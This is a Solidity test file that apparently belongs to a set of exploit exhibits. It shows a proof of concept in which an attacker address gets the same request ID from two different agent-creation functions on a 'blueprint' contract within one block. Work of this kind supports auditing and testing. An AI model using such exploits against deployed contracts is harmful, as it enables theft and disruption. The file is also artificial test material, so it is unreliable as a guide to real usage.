// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_185_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xA11CE);
        _attacker(attacker);
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 tokenId = 1;
        nft.mint(attacker, tokenId);
        blueprint.addWhitelistAddress(attacker);

        bytes32 pid = keccak256("same-block-collision-project");
        string memory proposal = "base64Proposal";
        string memory url = "https://example.com";

        vm.startPrank(attacker);

        bytes32 req1 = blueprint.createAgentWithNFT(pid, proposal, address(0), url, tokenId);

        bool ok;
        bytes32 req2;
        try blueprint.createAgentWithWhitelistUsers(pid, proposal, address(0), url, tokenId) returns (bytes32 r) {
            ok = true;
            req2 = r;
        } catch {
            ok = false;
        }

        vm.stopPrank();

        assertTrue(ok, "second createAgent reverted; no requestID collision");
        assertEq(req1, req2, "requestID collision did not occur");
    }
}
